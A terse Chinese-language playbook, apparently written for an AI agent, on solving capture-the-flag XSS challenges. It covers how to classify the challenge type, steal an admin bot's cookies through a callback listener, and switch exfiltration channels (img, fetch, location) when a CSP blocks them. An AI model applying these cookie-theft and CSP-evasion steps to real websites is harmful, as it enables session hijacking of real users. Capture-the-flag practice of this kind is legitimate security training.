先判场景再选武器，信号清单：① 题面文字「管理员会查看/review/report 你的提交」→ 外部 Admin Bot 访问你的链接 → `callback_listener start` 收 Cookie，URL 里带 `?q=<payload>`；② 提交后直接回显「过滤提示/报错/Flag」→ 服务端校验 Bot → `batch_probe fuzz_payloads` 并发变体聚类，**不要干等回调**；③ 页面有 meta refresh / 定时 `/api/report` 轮询 → Bot 会自动扫你注入的内容 → 两种打法都通；④ DOM XSS（payload 只在浏览器端进 sink，服务端不处理）→ 必须 `browser_inspect navigate` + `js_expr` 实测渲染。判定信号：`callback_listener poll` 收到带 `d=` Cookie 参数的 GET 即外带成功；Bot 不主动访问时检查 URL 是否需 `URL 编码` 后仍可达、CSP 是否挡了 `img` 外链（改用 `fetch`/`location=`）。Flag 判定：Cookie 里截取、或 Bot 二次访问注入页回显。停损：外部 Bot 场景 3 分钟 poll 无回访 → 换外带协议（img→fetch→location）、换注入位（ref→body→url）；服务端场景连续 2 轮聚类无存活组记 `rule_out`。
